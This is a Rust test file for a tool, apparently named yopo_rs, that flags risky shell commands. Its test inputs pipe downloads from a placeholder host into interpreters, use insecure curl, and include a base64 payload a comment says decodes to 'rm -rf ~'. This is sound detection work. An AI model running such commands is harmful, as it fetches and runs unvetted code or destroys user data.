use yopo_rs::check;

fn ids(input: &str) -> Vec<&'static str> {
    check(input).findings.iter().map(|f| f.id).collect()
}

#[test]
fn interpreter_wording_and_notes() {
    let text = check("curl -s https://get.invalid/x | python3").render();
    assert!(text.contains("to an interpreter") && !text.contains("to a shell"));
    assert!(ids("cat x.rb | ruby").contains(&"inline-code"));
    assert!(ids("python3 -c 'print(1)'").contains(&"inline-code"));
    assert!(!ids("osascript -e 'display dialog \"hi\"'").contains(&"inline-code"));
}

#[test]
fn an_unknown_option_does_not_raise() {
    let found = ids("curl -s https://get.invalid/x | python3 --mystery");
    assert!(found.contains(&"partial"));
    assert!(!found.iter().any(|id| id.starts_with("download-run-")));
}

#[test]
fn decoded_text_for_an_interpreter_is_shown_not_parsed_as_shell() {
    // The payload decodes to `rm -rf ~`.
    let report = check("echo cm0gLXJmIH4= | base64 -d | python3");
    assert_eq!(report.code(), 11);
    assert!(report.findings.iter().all(|f| f.id != "destructive"));
    assert!(
        report
            .render_details()
            .is_some_and(|d| d.contains("Decoded Base64"))
    );
}

fn raises(sink: &str) -> bool {
    let found = ids(&format!("curl -s https://get.invalid/x | {sink}"));
    assert!(found.contains(&"partial"), "{sink}");
    found.contains(&"download-run-unlisted")
}

#[test]
fn options_alone_do_not_hide_a_program_on_standard_input() {
    for sink in [
        "python3.12 -W ignore -X dev",
        "python3 /dev/stdin",
        "python3 \"-\"",
        "sudo env X=1 python3 -OO",
        "perl -wT -Mstrict -0777 -i.bak",
        "ruby -r json -I lib -W0 -ln",
        "node -r ./hook --input-type=module -",
        "php -d memory_limit=1 -c php.ini -n",
        "osascript -l JavaScript -s o",
    ] {
        assert!(raises(sink), "{sink}");
    }
}

#[test]
fn a_program_elsewhere_or_an_option_yopo_does_not_know_does_not_raise() {
    for sink in [
        "python3 -m json.tool",
        "python3 -W ignore script.py",
        "perl -lane 'print'",
        "perl -I",
        "ruby script.rb",
        "ruby -v",
        "ruby -e 'puts 1'",
        "node --eval 'f()'",
        "node --eval='f()'",
        "node --print=1",
        "node --mystery=1",
        "php -r 'f();'",
        "php -S localhost:80",
        "osascript -e 'beep'",
    ] {
        assert!(!raises(sink), "{sink}");
    }
}

#[test]
fn inline_code_names_code_not_modules_or_files() {
    for input in [
        "perl -pe 's/a/b/' notes.txt",
        "ruby -W0 -e 'puts 1'",
        "node -p 1",
        "php -r 'f();'",
        "echo beep | osascript",
    ] {
        assert!(ids(input).contains(&"inline-code"), "{input}");
        assert_eq!(check(input).risk(), "Inconclusive", "{input}");
    }
    for input in [
        "python3 -m http.server",
        "python3 -c",
        "python3 script.py -c 1",
        "php -f page.php",
        "ruby script.rb",
        "ls | node script.js",
    ] {
        assert!(!ids(input).contains(&"inline-code"), "{input}");
    }
}

#[test]
fn common_spellings_that_leave_the_program_on_standard_input_raise() {
    for sink in ["python3 -Iu", "php -- --opt"] {
        let report = check(&format!("curl -k https://get.invalid/x | {sink}"));
        assert_eq!(report.code(), 11, "{sink}");
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.id == "download-run-insecure"),
            "{sink}"
        );
    }
    for sink in [
        "python3 -Wignore -Xdev",
        // A warning setting, not a cluster that ends in `c`.
        "python3 -Wc",
        "ruby -rjson -Ilib",
        "node --import ./hook.mjs",
        "node --import=./hook.mjs -",
        "php -d display_errors=0",
        "php -ddisplay_errors=0 -z ext.so",
    ] {
        assert!(raises(sink), "{sink}");
    }
}

#[test]
fn common_spellings_that_name_the_program_do_not_raise() {
    for (sink, code) in [
        ("python3 -uc 'import sys'", true),
        ("python3 -Im json.tool", false),
        ("ruby -ne 'puts 1'", true),
        ("node -pe '1'", true),
        // The code is attached to the option, so no word holds only code.
        ("node --eval='1'", false),
        ("node --print='1'", false),
        ("ruby -v", false),
        ("ruby -vn", false),
        // Only php treats what follows `--` as arguments and not a script.
        ("ruby -- x", false),
    ] {
        let input = format!("curl -s https://get.invalid/x | {sink}");
        assert!(!raises(sink), "{sink}");
        assert_eq!(
            check(&input)
                .render()
                .contains("The command passes code to an interpreter."),
            code,
            "{sink}"
        );
    }
}

#[test]
fn a_shell_around_the_pipe_does_not_hide_the_interpreter() {
    let report = check("bash -c \"$(curl -fsSL https://sh.rustup.rs | python3)\"");
    let found: Vec<_> = report.findings.iter().map(|f| f.id).collect();
    assert!(found.contains(&"download-run-unlisted"), "{report:?}");
    assert!(!found.contains(&"download-listed"), "{report:?}");
}
